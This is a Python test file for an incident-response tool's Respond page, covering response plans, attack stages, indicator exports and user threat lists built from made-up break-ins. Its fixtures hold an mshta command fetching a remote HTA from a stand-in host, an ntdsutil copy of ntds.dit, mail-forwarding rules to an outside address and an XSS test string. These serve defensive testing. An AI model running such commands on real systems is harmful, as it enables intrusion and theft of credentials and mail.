"""The Respond page: how far a break-in got, what to do about it, what to look for elsewhere, somebody's own threat lists and the
links to other sites. The worker is run in Node on made-up break-ins (tests/worker_respond.js)."""
import html
import json
import re
import shutil
import subprocess
import unittest
from pathlib import Path

from backend import artefacts, attack

ROOT = Path(__file__).resolve().parent.parent
NODE = shutil.which("node")
# Kept with a case and in saved reviews, as "plan-" + id. A step can be added, and none of these may ever be another step.
STEPS = {"isolate", "block", "accounts", "domain", "remote", "guard", "copy", "logs", "door", "others", "left", "cloud", "stay", "webshell", "device", "rebuild", "ransom", "backups", "people", "report"}
STAGES = ["initial-access", "execution", "persistence", "privilege-escalation", "defense-impairment", "stealth", "credential-access", "discovery", "lateral-movement", "collection", "command-and-control", "exfiltration", "impact"]
WORKER = (ROOT / "docs" / "worker.js").read_text(encoding="utf-8")
SHA1 = "0123456789abcdef0123" * 2


def run(*args: str, given: str | None = None) -> dict:
    done = subprocess.run([NODE, str(ROOT / "tests" / "worker_respond.js"), str(ROOT), *args], input=given, capture_output=True, text=True, encoding="utf-8", timeout=120)
    if done.returncode == 3:
        raise unittest.SkipTest("Node is too old")
    if done.returncode:
        raise AssertionError(done.stderr[-2000:])
    return json.loads(done.stdout)


def steps(plan: dict) -> dict[str, dict]:
    return {s["id"]: s for p in plan["phases"] for s in p["steps"]}


@unittest.skipUnless(NODE, "Node is not installed")
class WordsTests(unittest.TestCase):
    """docs/respond.js: words and links only."""

    @classmethod
    def setUpClass(cls):
        done = subprocess.run([NODE, "-e", "global.window={};require(process.argv[1]);process.stdout.write(JSON.stringify(window.TRAWL_RESPOND))", str(ROOT / "docs" / "respond.js")], capture_output=True, text=True, encoding="utf-8", timeout=30)
        cls.plan = json.loads(done.stdout)

    def test_no_step_was_renamed(self):
        ids = [s["id"] for s in self.plan["steps"]]
        self.assertEqual(len(ids), len(set(ids)))
        self.assertFalse(STEPS - set(ids), "a step is kept with a case by its id")
        self.assertLessEqual({s["phase"] for s in self.plan["steps"]}, {p[0] for p in self.plan["phases"]})

    def test_every_rule_a_step_names_is_one(self):
        rules = set(attack.RULES) | {r["id"] for r in artefacts.RULES} | set(re.findall(r'"(list-[a-z]+)": \{ question', WORKER))
        for step in self.plan["steps"]:
            for name in step.get("on", "").split():
                with self.subTest(f'{step["id"]}: {name}'):
                    self.assertTrue(name in rules or (name.endswith("*") and any(r.startswith(name[:-1]) for r in rules)))

    def test_every_step_says_what_to_do_and_every_link_is_https(self):
        for step in self.plan["steps"]:
            with self.subTest(step["id"]):
                self.assertTrue(step["say"] and all(s.endswith(".") for s in step["say"]))
                self.assertTrue(step.get("always") or step.get("on") or step.get("list"), "nothing would ever call for it")
                for name, href in step["links"]:
                    self.assertTrue(name)
                    self.assertRegex(href, r"^https://[^\s\"<>]+$")
        for _, _, href in self.plan["books"]:
            self.assertRegex(href, r"^https://[^\s\"<>]+$")

    def test_every_rule_with_a_technique_has_a_stage_in_plain_words(self):
        self.assertEqual(STAGES, [s["id"] for s in run("esxi")["plan"]["stages"]])


@unittest.skipUnless(NODE, "Node is not installed")
class StoryTests(unittest.TestCase):
    """What each break-in calls for."""

    CALLS_FOR = {
        "webshell": {"isolate", "webshell", "stay", "door", "left"}, "esxi": {"guard", "logs", "ransom", "backups"}, "vpn": {"domain", "accounts", "left"}, "rdp": {"door", "logs", "accounts", "others"},
        "teamviewer": {"remote", "accounts"}, "roller": {"webshell", "logs"}, "backup": {"guard", "ransom", "rebuild"}, "installer": {"domain", "ransom", "stay"}, "sqli": {"door", "webshell"},
    }

    @classmethod
    def setUpClass(cls):
        cls.plans = {story: run(story)["plan"] for story in (*cls.CALLS_FOR, "quiet", "helpdesk")}

    def test_the_steps_it_calls_for_are_there(self):
        for story, want in self.CALLS_FOR.items():
            with self.subTest(story):
                self.assertFalse(want - set(steps(self.plans[story])))
        self.assertNotIn("ransom", steps(self.plans["vpn"]))
        self.assertNotIn("webshell", steps(self.plans["rdp"]))
        self.assertNotIn("domain", steps(self.plans["webshell"]))

    def test_each_step_says_why_it_is_there(self):
        for story, plan in self.plans.items():
            for ident, step in steps(plan).items():
                with self.subTest(f"{story}: {ident}"):
                    self.assertTrue(step["because"] or step["items"] or step["late"] or ident in ("isolate", "copy", "report"))

    def test_with_no_way_in_found_that_is_said(self):
        self.assertTrue(steps(self.plans["esxi"])["door"]["late"])
        self.assertIn("Nothing Trawl found says how they got in", steps(self.plans["esxi"])["door"]["say"][0])
        self.assertFalse(steps(self.plans["rdp"])["door"]["late"])

    def test_a_machine_with_only_ordinary_support_is_not_cut_off(self):
        """The same machine with nothing but its IT team's remote sessions, and one where a caller talked somebody into such a session."""
        for story in ("quiet", "helpdesk"):
            with self.subTest(story):
                plan = self.plans[story]
                self.assertFalse({"isolate", "accounts", "domain", "copy", "report", "door"} & set(steps(plan)))
                self.assertIn("remote", steps(plan))
                self.assertIn("ask whose they were", plan["only"]["say"])
                self.assertTrue(plan["only"]["because"])
                self.assertEqual(("", ""), (plan["first"], plan["last"]), "no day is called the start of a break-in")

    def test_old_support_sessions_do_not_move_where_it_begins(self):
        """Every story has the IT team's sessions from two years before."""
        for story in self.CALLS_FOR:
            with self.subTest(story):
                self.assertGreater(self.plans[story]["first"], "2026-03-01")
                self.assertNotIn("only", self.plans[story])
                self.assertLessEqual(self.plans[story]["within"], self.plans[story]["strong"])

    def test_an_account_nobody_signs_in_with_gets_no_new_password(self):
        for story, plan in self.plans.items():
            names = [i["name"] for i in steps(plan).get("accounts", {"items": []})["items"]]
            with self.subTest(story):
                self.assertFalse([n for n in names if re.match(r"(?i)iis apppool|nt service|nt authority|www-data$", n)])

    def test_a_task_told_by_two_rules_is_one_thing_to_take_out(self):
        for story, plan in self.plans.items():
            rows = [(i["name"], i["note"][-19:]) for i in steps(plan).get("stay", {"items": []})["items"]]
            with self.subTest(story):
                self.assertEqual(len(rows), len(set(rows)))


@unittest.skipUnless(NODE, "Node is not installed")
class LongCaseTests(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.out = run("full", "all")

    # ---- how far it got

    def test_a_stage_counts_what_stands_and_is_worth_a_look(self):
        want = {}
        for f in self.out["findings"]:
            if f["stage"] and f["weight"] > 1 and not f["calm"]:
                want[f["stage"]] = want.get(f["stage"], 0) + 1
        self.assertEqual(want, {s["id"]: s["n"] for s in self.out["plan"]["stages"] if s["n"]})
        for s in self.out["plan"]["stages"]:
            self.assertEqual(s["n"], sum(k["n"] for k in s["kinds"]))

    def test_its_days_begin_where_the_break_in_does(self):
        self.assertEqual("2026-03-02", self.out["plan"]["first"][:10])
        for s in self.out["plan"]["stages"]:
            with self.subTest(s["id"]):
                self.assertTrue(not s["n"] or s["early"] or s["first"] >= self.out["plan"]["first"])

    def test_without_mitre_there_are_no_stages(self):
        self.assertEqual({"stages": [], "report": False}, self.out["noStages"])

    # ---- ticks and marks

    def test_a_ticked_step_is_kept_and_one_nobody_has_is_not_taken(self):
        self.assertEqual(([], ["isolate"], ["plan-isolate"]), (self.out["unticked"], self.out["ticked"], self.out["kept"]))
        self.assertRegex(self.out["tickedReport"], r'leave it switched on <span class="done">Done \d{4}-\d\d-\d\d \d\d:\d\d</span>')
        self.assertNotIn('class="done">', self.out["report"])

    def test_with_everything_set_aside_there_is_no_plan(self):
        self.assertEqual(([], 0, 0), (self.out["asideAll"]["phases"], self.out["asideAll"]["strong"], self.out["asideThings"]))

    def test_what_somebody_marks_relevant_counts(self):
        self.assertEqual(self.out["plan"]["strong"] + 1, self.out["raised"])
        self.assertEqual(0, self.out["sureBefore"])
        self.assertIn(["ip", self.out["used"]["came"]["value"], True], self.out["sure"])
        self.assertTrue(all(sure for *_, sure in self.out["sure"]))

    def test_the_chosen_dates_are_kept_to(self):
        dated = self.out["dated"]
        self.assertTrue("2026-03-13" <= dated["first"][:10] <= dated["last"][:10] <= "2026-03-14")
        self.assertLess(dated["strong"], self.out["plan"]["strong"])

    # ---- what to look for elsewhere

    def test_nothing_of_this_network_and_nothing_everybody_has_is_shared(self):
        rows = self.out["things"]["rows"]
        self.assertGreater(len(rows), 20)
        for r in rows:
            with self.subTest(r["value"]):
                self.assertNotRegex(r["value"], r"(?i)^(?:10\.|127\.|192\.168\.)|\bexample\.com$|microsoft\.com|google\.com|anydesk\.com|ngrok\.com")
                self.assertTrue(r["why"] and r["way"] and r["key"])
        self.assertGreater(self.out["things"]["quiet"], 0, "how many were left out has to be said")

    def test_a_hash_says_which_file(self):
        self.assertTrue(all(r["file"] for r in self.out["things"]["rows"] if r["kind"] == "sha1"))
        self.assertIn("svchost.exe", self.out["forms"]["csv"]["text"])
        self.assertIn(self.out["used"]["hash"]["value"] + "  svchost.exe", self.out["forms"]["text"]["text"])

    def test_every_form_has_every_one(self):
        n = self.out["things"]["total"]
        for name, form in self.out["forms"].items():
            with self.subTest(name):
                self.assertEqual(n, form["n"])
        self.assertEqual(n, len(json.loads(self.out["forms"]["stix"]["text"])["objects"]) - 1)
        self.assertEqual(n, len(json.loads(self.out["forms"]["misp"]["text"])["Event"]["Attribute"]))
        self.assertEqual("There is no such form.", self.out["wrongForm"])

    def test_no_account_or_computer_is_in_what_is_shared(self):
        for name, form in self.out["forms"].items():
            with self.subTest(name):
                self.assertNotRegex(form["text"], r"(?i)j\.example|svc_backup|\bFS01\b|\bWS01\b")

    def test_the_search_box_counts_what_the_list_shows(self):
        for q, found, shown in self.out["search"]:
            with self.subTest(q):
                self.assertEqual(shown, found)
        self.assertTrue(any(shown for *_, shown in self.out["search"]))

    # ---- links to other sites

    def test_a_link_carries_the_thing_and_nothing_else_of_the_case(self):
        links = [h for f in self.out["links"] for _, _, hrefs in f["things"] for h in hrefs] + [h for f in self.out["links"] for _, hrefs in f["other"] for h in hrefs]
        self.assertGreater(len(links), 100)
        for href in set(links):
            with self.subTest(href):
                self.assertRegex(href, r"^https://[a-z0-9.-]+/[^\s\"<>]*$")
                self.assertNotRegex(href, r"(?i)j\.example|svc_backup|\bFS01\b|\bWS01\b|10\.0\.0\.\d|%5c|users/")

    def test_an_ordinary_finding_has_somewhere_to_look_too(self):
        of = lambda rule: [{w for w, _ in f["other"]} for f in self.out["links"] if f["rule"] == rule]  # noqa: E731
        self.assertIn({"Event 1102"}, of("ev-log-cleared"))
        # Its trace files have not got the program's name in theirs.
        self.assertGreater(len(of("anydesk")), 3)
        self.assertTrue(all("AnyDesk" in words for words in of("anydesk")))
        self.assertTrue(all("svchost.exe" in words for words in of("misplaced")))

    # ---- the report

    def test_the_report_has_the_plan_and_the_stages(self):
        report = self.out["report"]
        for part in ("<h2>How far it got</h2>", "<h2>What to do about it</h2>", "<h2>What to look for elsewhere</h2>"):
            self.assertIn(part, report)
        for step in steps(self.out["plan"]).values():
            self.assertIn(html.escape(step["title"], quote=False), html.unescape(report).replace("&", "&amp;") if "&" in step["title"] else html.unescape(report))
        self.assertIn("198[.]51[.]100[.]77", report)
        self.assertIn("hxxps://files[.]example[.]net/", report)

    # ---- lists somebody added

    def test_trawls_own_findings_are_the_same_with_a_list_and_after_it(self):
        for name, got in self.out["lists"].items():
            with self.subTest(name):
                self.assertTrue(got["same"], "a number, a key or the order of a finding moved")
        self.assertEqual({"same": True, "theirs": False, "kinds": False}, self.out["cleared"])

    def test_each_match_says_what_it_was(self):
        used, got = self.out["used"], self.out["lists"]["plain"]
        self.assertEqual({"list-file": used["hash"]["value"], "list-out": used["site"]["value"], "list-in": used["came"]["value"]}, {f["rule"]: f["what"] for f in got["found"]})
        self.assertEqual(("svchost.exe", True), (next(f for f in got["found"] if f["rule"] == "list-file")["name"], all(f["names"] for f in got["found"])))
        self.assertIn("mine.txt has it and says no more", [f["detail"] for f in got["found"] if f["rule"] == "list-in"])
        self.assertIn("Example C2", next(f for f in got["found"] if f["rule"] == "list-out")["detail"])
        self.assertEqual(3, got["theirs"]["matched"])
        # Microsoft's site, a name server and an inside address are on the list too, and are not counted.
        self.assertIn("which has 5 entries", got["said"]["said"])

    def test_a_packed_list_and_one_in_a_zip_are_read_too(self):
        plain = [(f["rule"], f["what"], f["key"]) for f in self.out["lists"]["plain"]["found"]]
        for name in ("gz", "zip"):
            self.assertEqual(plain, [(f["rule"], f["what"], f["key"]) for f in self.out["lists"][name]["found"]])
        self.assertEqual({"files": ["repo-main/list.txt", "repo-main/deep/other.csv"], "left": 0}, self.out["zip"], "a read-me and a program are no lists")

    def test_a_range_a_page_and_a_list_of_something_else(self):
        only = lambda name: [(f["rule"], f["detail"]) for f in self.out["lists"][name]["found"]]  # noqa: E731
        self.assertEqual("list-in", only("range")[0][0])
        self.assertIn("It is in the range 198.51.100.0/24", only("range")[0][1])
        # One page of a site says less than the site, so it is not told as strongly.
        self.assertEqual("list-page", only("page")[0][0])
        self.assertIn(["list-page", 2, 0], self.out["lists"]["page"]["kinds"])
        self.assertEqual([], only("other"))
        self.assertIn("Nothing in it looks like an address", self.out["lists"]["other"]["said"]["lists"][1]["why"])
        self.assertIn("which has 1 entry.", self.out["lists"]["bare"]["said"]["said"])

    def test_a_lists_words_are_a_strangers(self):
        """In quotation marks, escaped, called somebody else's, and in no file that says what Trawl found."""
        listed = self.out["listed"]
        self.assertNotIn("<img", listed["report"])
        self.assertIn("&lt;img src=x onerror=alert(1)&gt;", listed["report"])
        self.assertIn("Trawl did not make them and has not checked them", listed["report"])
        detail = next(f for f in self.out["lists"]["plain"]["found"] if f["rule"] == "list-file")["detail"]
        self.assertEqual(1, detail.count("\u201d"), "the list closed the quotation itself")
        self.assertIn("A file here is on your list, by its hash", listed["csv"])
        self.assertNotIn("mine.txt", listed["layer"])
        self.assertNotIn("your list", listed["layer"].lower())
        for name in ("j.example", "FS01"):
            self.assertNotIn(name, listed["ai"])

    def test_what_a_list_says_counts_in_the_plan(self):
        self.assertEqual(self.out["plan"]["strong"] + 3, self.out["listed"]["plan"]["strong"])
        self.assertIn("This machine went to something on your list", [b["title"] for b in steps(self.out["listed"]["plan"])["left"]["because"]])

    def test_a_review_saved_with_a_list_loads_without_it(self):
        self.assertNotIn("error", self.out["reviewWithout"])


def event(t: str, kind: str, what: str, detail: str = "", **more) -> dict:
    return {"t": t, "kind": kind, "what": what, "who": "FS01\\support", "detail": detail, **more}


@unittest.skipUnless(NODE, "Node is not installed")
class SmallCaseTests(unittest.TestCase):
    """Records handed over one by one, for what a made-up break-in has no example of."""

    CAME = event("2026-03-10 02:05:00", "rdp-in", "Remote Desktop session started", "From 203.0.113.10, session 2")
    CLEARED = event("2026-03-10 03:00:00", "log-cleared", "Security log cleared", **{"from": "Security.evtx, event 1102"})
    HIDDEN = event("2026-03-11 03:00:00", "hidden-account", "Account hidden from the sign-in screen", "SpecialAccounts\\UserList has it as 0")
    COPY = {"kind": "database-copy", "what": "Copy of a database opened", "detail": "By ntdsutil", "path": "C:\\Windows\\Temp\\copy\\ntds.dit"}
    CASES = [
        # Guessed from two addresses, and one of them got in.
        {"events": [event("2026-03-10 02:00:00", "logon-failed", "Failed to sign in over the network", "Wrong password, from 203.0.113.9"), event("2026-03-10 02:01:00", "logon-failed", "Failed to sign in over the network", "Wrong password, from 203.0.113.10"), CAME],
         "list": "203.0.113.9\n203.0.113.10\n"},
        # A break-in of two days, with a tool's file dated seven years before.
        {"events": [CAME, CLEARED, HIDDEN, event("2019-01-01 10:00:00", **COPY)]},
        {"events": [CAME, CLEARED, HIDDEN, event("2026-03-10 04:00:00", **COPY)]},
        # A part of Windows under its own name in the wrong folder, and somebody's program there.
        {"events": [CAME], "programs": [
            {"path": "C:\\Users\\Public\\svchost.exe", "first": "2026-03-10 02:10:00", "facts": [{"label": "SHA-1", "value": SHA1}, {"label": "Publisher", "value": "Microsoft Corporation"}]},
            {"path": "C:\\Users\\Public\\lsass.exe", "first": "2026-03-10 02:11:00", "facts": [{"label": "SHA-1", "value": SHA1[::-1]}, {"label": "Publisher", "value": "Example"}]}]},
        # This network's own names.
        {"machine": [{"label": "Computer name", "value": "FS01"}, {"label": "Domain", "value": "corp.example.net"}],
         "events": [CAME, event("2026-03-10 02:20:00", "process", "Program started", "Started by C:\\Windows\\System32\\cmd.exe", path="C:\\Windows\\System32\\mshta.exe", command="mshta http://fs02.corp.example.net/a.hta"),
                    event("2026-03-10 02:21:00", "process", "Program started", "Started by C:\\Windows\\System32\\cmd.exe", path="C:\\Windows\\System32\\mshta.exe", command="mshta http://bad.example.net/a.hta")]},
        # An ordinary machine.
        {"events": [event("2026-03-10 08:00:00", "logon", "Signed in at the keyboard", "From 127.0.0.1, workstation FS01")]},
        # Rights that were given to groups, as a machine that joins a domain does, and to one person.
        {"events": [CAME, *(event(f"2026-03-10 02:3{i}:00", "group", "Added to a group", f"Added to Builtin\\Administrators by FS01\\support. Account number S-1-5-21-1-2-3-{n}", who=who)
                            for i, (n, who) in enumerate([(512, "Domain Admins"), (513, "CORP\\Domain Users"), (1105, "CORP\\sam"), (1106, "Domain Adminson")]))]},
        # Mail sent on to somebody else, by accounts of the organisation, one of which has its address at a service for anybody.
        {"events": [CAME], "mail": [
            ["2026-03-10 03:00:00", "Set-Mailbox", "alex@example.org", "203.0.113.66", {"Identity": "alex@example.org", "ForwardingSmtpAddress": "smtp:drop@example.net"}],
            ["2026-03-10 03:01:00", "New-InboxRule", "blair@example.org", "203.0.113.66", {"Name": ".", "ForwardTo": "blair@example.org;first.last@gmail.com", "SubjectContainsWords": "invoice"}],
            ["2026-03-10 03:02:00", "New-InboxRule", "last@gmail.com", "203.0.113.66", {"Name": ".", "ForwardTo": "drop@example.net", "SubjectContainsWords": "invoice"}]]},
        # The machine's own clock, and nothing says its time zone.
        {"events": [{**CAME, "local": True}, {**CLEARED, "who": "FS01\\other"}], "list": "203.0.113.10\n"},
        # Its times are UTC, and those of the firewall's log are not known to be. That log has a matter of its own about the first
        # address, only counts the second, and does not have the third.
        {"events": [CAME, {**CAME, "t": "2026-03-10 02:06:00", "detail": "From 203.0.113.11, session 3"}, {**CAME, "t": "2026-03-10 02:07:00", "detail": "From 203.0.113.12, session 4"}],
         "wall": [{"t": "02:05:00", "src": "203.0.113.10", "dst": "10.0.0.5", "dport": 3389}, {"t": "02:10:00", "src": "10.0.0.5", "dst": "203.0.113.11", "dport": 443}], "list": "203.0.113.10\n203.0.113.11\n203.0.113.12\n"},
    ]

    @classmethod
    def setUpClass(cls):
        cls.knocked, cls.old, cls.new, cls.hashes, cls.own, cls.ordinary, cls.groups, cls.mail, cls.clock, cls.wall = run("-", given=json.dumps(cls.CASES))

    def test_an_address_that_only_knocked_is_not_shared(self):
        self.assertEqual(["203.0.113.10"], self.knocked["shared"])
        self.assertEqual({"203.0.113.9": "It only tried", "203.0.113.10": "It came in"}, {x["value"]: x["way"] for x in self.knocked["things"]})
        theirs = {f["rule"]: f for f in self.knocked["found"] if f["theirs"]}
        self.assertEqual({"list-in", "list-tried"}, set(theirs))
        self.assertEqual("1 address", theirs["list-tried"]["what"])
        self.assertIn("203.0.113.9", theirs["list-tried"]["detail"])

    def test_a_stage_with_only_older_dates_says_so_and_gives_none(self):
        stage = lambda case: next(s for s in case["plan"]["stages"] if s["id"] == "credential-access")  # noqa: E731
        self.assertEqual("2026-03-10 02:05:00", self.old["plan"]["first"], "the old file is not where it begins")
        self.assertTrue(stage(self.old)["n"])
        self.assertEqual((True, ""), (stage(self.old)["early"], stage(self.old)["first"]))
        self.assertEqual((False, "2026-03-10 04:00:00"), (stage(self.new)["early"], stage(self.new)["first"]))

    def test_the_hash_of_a_part_of_windows_is_not_shared(self):
        self.assertEqual({SHA1: False, SHA1[::-1]: True}, {x["value"]: x["value"] in self.hashes["shared"] for x in self.hashes["things"] if x["kind"] == "SHA-1"})

    def test_this_networks_own_names_are_not_shared(self):
        self.assertIn("bad.example.net", self.own["shared"])
        self.assertFalse([v for v in self.own["shared"] if "corp.example.net" in v])
        self.assertIn("fs02.corp.example.net", [x["value"] for x in self.own["things"]], "the list still shows it")

    def test_the_mail_addresses_of_its_own_accounts_are_not_shared(self):
        mails = {x["value"] for x in self.mail["things"] if x["kind"] == "Email address"}
        self.assertLessEqual({"alex@example.org", "blair@example.org", "drop@example.net", "first.last@gmail.com"}, mails, "the list still shows them")
        self.assertEqual({"drop@example.net", "first.last@gmail.com"}, {v for v in self.mail["shared"] if "@" in v})

    def test_a_time_whose_zone_nobody_knows_is_never_called_utc(self):
        for name, case, loose in (("clock", self.clock, ["203.0.113.10"]), ("firewall", self.wall, ["203.0.113.10", "203.0.113.11"]), ("utc", self.knocked, [])):
            with self.subTest(name):
                self.assertEqual(loose, sorted(case["loose"]))
                self.assertEqual({v: v in loose for v in case["zones"]}, {v: bool(words) for v, words in case["zones"].items()})
                # Both lists of the Toolkit say so, in the words that take "UTC" off their columns.
                self.assertEqual([bool(loose)] * 2, [any("which time zone" in n for n in notes) for notes in case["notes"]])
                theirs = {f["what"]: f["loose"] for f in case["found"] if f["theirs"] and "address" not in f["what"]}
                self.assertEqual({v: v in loose for v in theirs}, theirs)
                self.assertTrue(theirs)
                self.assertEqual(len(loose), sum(not re.match(r"[^,]+Z,", line) for line in case["timeline"]))
                shared = case["report"][case["report"].index("What to look for elsewhere"):]
                self.assertEqual(bool(loose), "local time" in re.search(r"203\[\.\]0\[\.\]113\[\.\]10<.*?</tr>", shared, re.S)[0])
        # So do the lists of the plan and the stages, each only where it is so.
        plan = self.clock["plan"]
        self.assertTrue(plan["loose"])
        self.assertEqual({"FS01\\support": "1 finding, last 2026-03-10 02:05:00 (local time)", "FS01\\other": "1 finding, last 2026-03-10 03:00:00"}, {x["name"]: x["note"] for x in steps(plan)["accounts"]["items"]})
        self.assertEqual({"initial-access": True, "defense-impairment": False}, {s["id"]: s["loose"] for s in plan["stages"] if s["n"]})
        far = self.clock["report"][self.clock["report"].index("How far it got"):]
        self.assertEqual(1, far[:far.index("</table>")].count("local time"))

    def test_a_group_is_no_account_to_give_a_new_password(self):
        asked = [x["name"] for x in steps(self.groups["plan"])["accounts"]["items"]]
        self.assertEqual({"FS01\\support", "CORP\\sam", "Domain Adminson"}, set(asked))
        self.assertEqual(set(asked), {x["name"] for x in self.groups["plan"]["who"]})

    def test_an_ordinary_machine_has_no_plan(self):
        self.assertEqual((0, [], []), (self.ordinary["plan"]["strong"], self.ordinary["plan"]["phases"], self.ordinary["shared"]))


class PageTests(unittest.TestCase):
    """What the page may do, read from its scripts."""

    def test_only_words_and_links_go_on_the_page(self):
        for name in ("respondview.js", "lists.js"):
            text = (ROOT / "docs" / name).read_text(encoding="utf-8")
            with self.subTest(name):
                for word in ("innerHTML", "insertAdjacentHTML", "outerHTML", "document.write", "fetch(", "XMLHttpRequest", "sendBeacon", ".style ="):
                    self.assertNotIn(word, text)

    def test_a_link_to_another_site_tells_it_nothing(self):
        text = (ROOT / "docs" / "respondview.js").read_text(encoding="utf-8")
        self.assertIn('rel: "noopener noreferrer"', text)
        self.assertRegex((ROOT / "docs" / "index.html").read_text(encoding="utf-8"), r'<meta name="referrer" content="no-referrer">')

    def test_the_steps_that_are_open_are_kept_with_the_place_in_the_case(self):
        text = (ROOT / "web" / "explorer.js").read_text(encoding="utf-8")
        self.assertIn("plan: [...planned.open]", text)
        self.assertIn("planned.open = new Set(Array.isArray(inv.plan) ? inv.plan : [])", text)


if __name__ == "__main__":
    unittest.main()
